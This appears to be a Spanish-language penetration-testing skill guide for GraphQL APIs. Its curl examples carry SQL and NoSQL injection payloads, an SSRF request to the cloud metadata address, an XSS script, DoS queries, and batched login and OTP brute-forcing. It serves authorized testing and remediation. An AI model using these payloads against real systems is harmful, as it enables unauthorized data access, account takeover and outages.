---
name: realizacion-evaluacion-seguridad-graphql
description: Evalúa endpoints de API GraphQL en busca de fugas de introspección, ataques
  de inyección, fallos de autorización y vulnerabilidades de denegación de servicio
  durante pruebas de seguridad autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- pruebas-de-penetracion
- graphql
- seguridad-de-api
- owasp
- seguridad-web
- introspeccion
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---

# Realización de Evaluación de Seguridad GraphQL

## Cuándo Usar

- Durante pruebas de penetración autorizadas cuando la aplicación objetivo utiliza una API GraphQL
- Al evaluar aplicaciones de página única (React, Vue, Angular) que se comunican mediante GraphQL
- Para evaluar backends de aplicaciones móviles que exponen endpoints GraphQL
- Al probar arquitecturas de microservicios con una puerta de enlace (*gateway*) o federación GraphQL
- Durante programas de recompensas por errores (*bug bounty*) dirigidos a API basadas en GraphQL

## Requisitos Previos

- **Autorización**: Acuerdo escrito de pruebas de penetración para el objetivo
- **Burp Suite Professional**: Con la extensión InQL para escaneo de GraphQL
- **GraphQL Voyager**: Herramienta de visualización de esquemas
- **InQL Scanner**: Extensión de Burp para introspección de GraphQL y generación de consultas
- **Altair GraphQL Client**: Cliente GraphQL de escritorio para pruebas interactivas
- **clairvoyance**: Enumeración de esquemas GraphQL cuando la introspección está deshabilitada
- **curl**: Para envío manual de consultas GraphQL

## Flujo de Trabajo

### Paso 1: Descubrir y Tomar Huella Digital de Endpoints GraphQL

Localiza endpoints GraphQL y confirma que GraphQL esté en ejecución.

```bash
# Common GraphQL endpoint paths
for path in graphql graphiql playground query gql api/graphql \
  v1/graphql v2/graphql graphql/console; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST -H "Content-Type: application/json" \
    -d '{"query":"{__typename}"}' \
    "https://target.example.com/$path")
  echo "$path: $status"
done

# Check for GraphQL IDEs (GraphiQL, Playground)
curl -s "https://target.example.com/graphiql" | grep -i "graphiql"
curl -s "https://target.example.com/graphql/playground" | grep -i "playground"

# Fingerprint GraphQL engine
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"{__typename}"}' \
  "https://target.example.com/graphql"
# Response varies by engine: Apollo returns "Query", Hasura returns "query_root"

# Check for WebSocket GraphQL subscriptions
# ws://target.example.com/graphql (or wss://)
```

### Paso 2: Realizar Introspección del Esquema

Extrae el esquema GraphQL completo para comprender la superficie de la API.

```bash
# Full introspection query
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name kind fields { name type { name kind ofType { name kind } } } } mutationType { fields { name } } queryType { fields { name } } subscriptionType { fields { name } } } }"}' \
  "https://target.example.com/graphql" | jq .

# Comprehensive introspection query
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"query IntrospectionQuery{__schema{queryType{name}mutationType{name}subscriptionType{name}types{...FullType}directives{name description locations args{...InputValue}}}}fragment FullType on __Type{kind name description fields(includeDeprecated:true){name description args{...InputValue}type{...TypeRef}isDeprecated deprecationReason}inputFields{...InputValue}interfaces{...TypeRef}enumValues(includeDeprecated:true){name description isDeprecated deprecationReason}possibleTypes{...TypeRef}}fragment InputValue on __InputValue{name description type{...TypeRef}defaultValue}fragment TypeRef on __Type{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name ofType{kind name}}}}}}}"}' \
  "https://target.example.com/graphql" | jq . > schema.json

# If introspection is disabled, use clairvoyance for schema enumeration
python3 -m clairvoyance \
  -u "https://target.example.com/graphql" \
  -w /usr/share/seclists/Discovery/Web-Content/graphql-field-names.txt \
  -o discovered-schema.json

# Visualize the schema using GraphQL Voyager
# Upload schema.json to https://graphql-kit.com/graphql-voyager/
```

### Paso 3: Probar la Autorización en Consultas y Mutaciones

Verifica que el control de acceso se aplique a nivel de campo y de objeto.

```bash
# Test querying all users (should require admin)
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '{"query":"{ users { id email role passwordHash } }"}' \
  "https://target.example.com/graphql" | jq .

# Test accessing sensitive fields on own user
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '{"query":"{ user(id: 1) { id email ssn creditCard internalNotes } }"}' \
  "https://target.example.com/graphql" | jq .

# Test mutation authorization (admin-only actions with user token)
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '{"query":"mutation { deleteUser(id: 2) { success } }"}' \
  "https://target.example.com/graphql" | jq .

curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '{"query":"mutation { updateUserRole(userId: 1, role: ADMIN) { id role } }"}' \
  "https://target.example.com/graphql" | jq .

# Test without any authentication
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users { id email } }"}' \
  "https://target.example.com/graphql" | jq .
```

### Paso 4: Probar Vulnerabilidades de Inyección

Evalúa las consultas GraphQL en busca de inyección SQL, inyección NoSQL y otros tipos de inyección.

```bash
# SQL injection in GraphQL arguments
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"{ user(name: \"admin\\\" OR 1=1--\") { id email } }"}' \
  "https://target.example.com/graphql" | jq .

# NoSQL injection (MongoDB)
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"{ users(filter: {email: {$ne: \"\"}}) { id email } }"}' \
  "https://target.example.com/graphql" | jq .

# Test for SSRF via GraphQL
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"mutation { importData(url: \"http://169.254.169.254/latest/meta-data/\") { result } }"}' \
  "https://target.example.com/graphql" | jq .

# Test for stored XSS via mutations
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"mutation { updateProfile(bio: \"<script>alert(1)</script>\") { id bio } }"}' \
  "https://target.example.com/graphql" | jq .

# GraphQL directive injection
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"{ user(id: 1) { email @deprecated } }"}' \
  "https://target.example.com/graphql" | jq .
```

### Paso 5: Probar Ataques de Denegación de Servicio

Evalúa los límites de complejidad de consultas y los controles de consumo de recursos.

```bash
# Deep nesting attack (query depth)
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"{ users { friends { friends { friends { friends { friends { friends { friends { name } } } } } } } } }"}' \
  "https://target.example.com/graphql" | jq .

# Width attack (requesting many fields)
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"{ u1: user(id:1){email} u2: user(id:2){email} u3: user(id:3){email} u4: user(id:4){email} u5: user(id:5){email} u6: user(id:6){email} u7: user(id:7){email} u8: user(id:8){email} u9: user(id:9){email} u10: user(id:10){email} }"}' \
  "https://target.example.com/graphql" | jq .

# Batch query attack
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '[{"query":"{ user(id:1){email} }"},{"query":"{ user(id:2){email} }"},{"query":"{ user(id:3){email} }"},{"query":"{ user(id:4){email} }"},{"query":"{ user(id:5){email} }"}]' \
  "https://target.example.com/graphql" | jq .

# Fragment-based circular reference
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users { ...A } } fragment A on User { friends { ...B } } fragment B on User { friends { ...A } }"}' \
  "https://target.example.com/graphql" | jq .

# Test for unbounded pagination
curl -s -X POST \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $TOKEN" \
  -d '{"query":"{ users(first: 1000000) { id email } }"}' \
  "https://target.example.com/graphql" | jq '.data.users | length'
```

### Paso 6: Probar el Procesamiento por Lotes para Omisión de Autenticación

Usa el procesamiento por lotes de consultas (*batching*) para fuerza bruta de credenciales u omisión de límites de frecuencia.

```bash
# Batch login attempts to bypass rate limiting
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '[
    {"query":"mutation{login(email:\"admin@target.com\",password:\"password1\"){token}}"},
    {"query":"mutation{login(email:\"admin@target.com\",password:\"password2\"){token}}"},
    {"query":"mutation{login(email:\"admin@target.com\",password:\"password3\"){token}}"},
    {"query":"mutation{login(email:\"admin@target.com\",password:\"admin123\"){token}}"},
    {"query":"mutation{login(email:\"admin@target.com\",password:\"letmein\"){token}}"}
  ]' \
  "https://target.example.com/graphql" | jq .

# Batch OTP verification attempts
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '[
    {"query":"mutation{verifyOTP(code:\"000000\"){success}}"},
    {"query":"mutation{verifyOTP(code:\"000001\"){success}}"},
    {"query":"mutation{verifyOTP(code:\"000002\"){success}}"},
    {"query":"mutation{verifyOTP(code:\"000003\"){success}}"},
    {"query":"mutation{verifyOTP(code:\"000004\"){success}}"}
  ]' \
  "https://target.example.com/graphql" | jq .

# Alias-based batching (same operation, different aliases)
curl -s -X POST \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { a1:login(email:\"admin@test.com\",password:\"pass1\"){token} a2:login(email:\"admin@test.com\",password:\"pass2\"){token} a3:login(email:\"admin@test.com\",password:\"pass3\"){token} }"}' \
  "https://target.example.com/graphql" | jq .
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| **Introspección** | Característica de GraphQL que expone el esquema completo, tipos, campos y mutaciones |
| **Profundidad de Consulta** | Nivel de anidamiento de una consulta GraphQL; consultas profundas pueden causar DoS |
| **Complejidad de Consulta** | Puntuación calculada a partir del costo de resolver cada campo en una consulta |
| **Procesamiento por Lotes (*Batching*)** | Envío de múltiples consultas en una sola solicitud HTTP para ejecución paralela |
| **Alias** | Característica de GraphQL que permite consultar el mismo campo varias veces con diferentes argumentos |
| **Fragmentos** | Selecciones de campos reutilizables que pueden causar referencias circulares si no se validan |
| **Problema N+1** | Resolvers no optimizados que provocan consultas exponenciales a la base de datos para campos anidados |
| **Autorización a Nivel de Campo** | Control de acceso aplicado a campos individuales en lugar de a tipos completos |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| **InQL (Extensión de Burp)** | Escáner de introspección GraphQL y generador de consultas para Burp Suite |
| **GraphQL Voyager** | Herramienta interactiva de visualización de esquemas |
| **Altair GraphQL Client** | IDE GraphQL de escritorio para crear y probar consultas |
| **clairvoyance** | Enumeración de esquemas cuando la introspección está deshabilitada |
| **graphql-cop** | Herramienta de auditoría de seguridad GraphQL (`pip install graphql-cop`) |
| **BatchQL** | Herramienta de ataque de procesamiento por lotes GraphQL para omisión de límite de frecuencia |

## Escenarios Comunes

### Escenario 1: La Introspección Expone el Esquema Interno
La introspección está habilitada en producción, revelando tipos internos como `AdminUser`, `InternalUser` y mutaciones como `deleteAllUsers`. Esto proporciona una hoja de ruta completa para ataques posteriores.

### Escenario 2: Falta de Autorización a Nivel de Campo
El tipo `User` expone los campos `passwordHash`, `ssn` e `internalNotes`. Aunque el frontend solo consulta `name` y `email`, cualquier usuario autenticado puede solicitar los campos sensibles directamente.

### Escenario 3: Omisión por Inicio de Sesión por Lotes
El endpoint GraphQL acepta consultas por lotes. Al enviar 1000 intentos de mutación de inicio de sesión en una sola solicitud HTTP, un atacante omite la limitación de frecuencia basada en IP que solo cuenta solicitudes HTTP.

### Escenario 4: DoS por Consulta Anidada
Una API de red social permite consultar `friends { friends { friends { ... } } }` hasta una profundidad ilimitada. Una consulta anidada de 10 niveles provoca que el servidor procese millones de consultas a la base de datos, causando denegación de servicio.

## Formato de Salida

```
## GraphQL Security Assessment Report

**Target**: https://target.example.com/graphql
**Engine**: Apollo Server 4.x
**Assessment Date**: 2024-01-15

### Findings Summary
| Finding | Severity | Status |
|---------|----------|--------|
| Introspection enabled in production | Medium | VULNERABLE |
| Missing field-level authorization | High | VULNERABLE |
| No query depth limit | High | VULNERABLE |
| Batch query rate limit bypass | High | VULNERABLE |
| GraphiQL IDE exposed | Low | VULNERABLE |
| SQL injection in user query | Critical | VULNERABLE |
| CSRF on mutations | Medium | PASS (custom header required) |

### Critical: SQL Injection via user Query
**Location**: `user(name: String)` query argument
**Payload**: `{ user(name: "' OR 1=1--") { id email role } }`
**Impact**: Full database read access via GraphQL interface

### High: Batch Authentication Bypass
**Location**: POST /graphql (array body)
**Payload**: Array of 100 login mutations in single request
**Impact**: Rate limiting bypassed; 100 password attempts per HTTP request

### Recommendation
1. Disable introspection in production environments
2. Implement field-level authorization on all sensitive fields
3. Set query depth limit (max 7-10 levels)
4. Set query complexity limit and cost analysis
5. Disable or rate-limit batch queries
6. Remove GraphiQL/Playground from production
7. Parameterize all database queries in resolvers
```
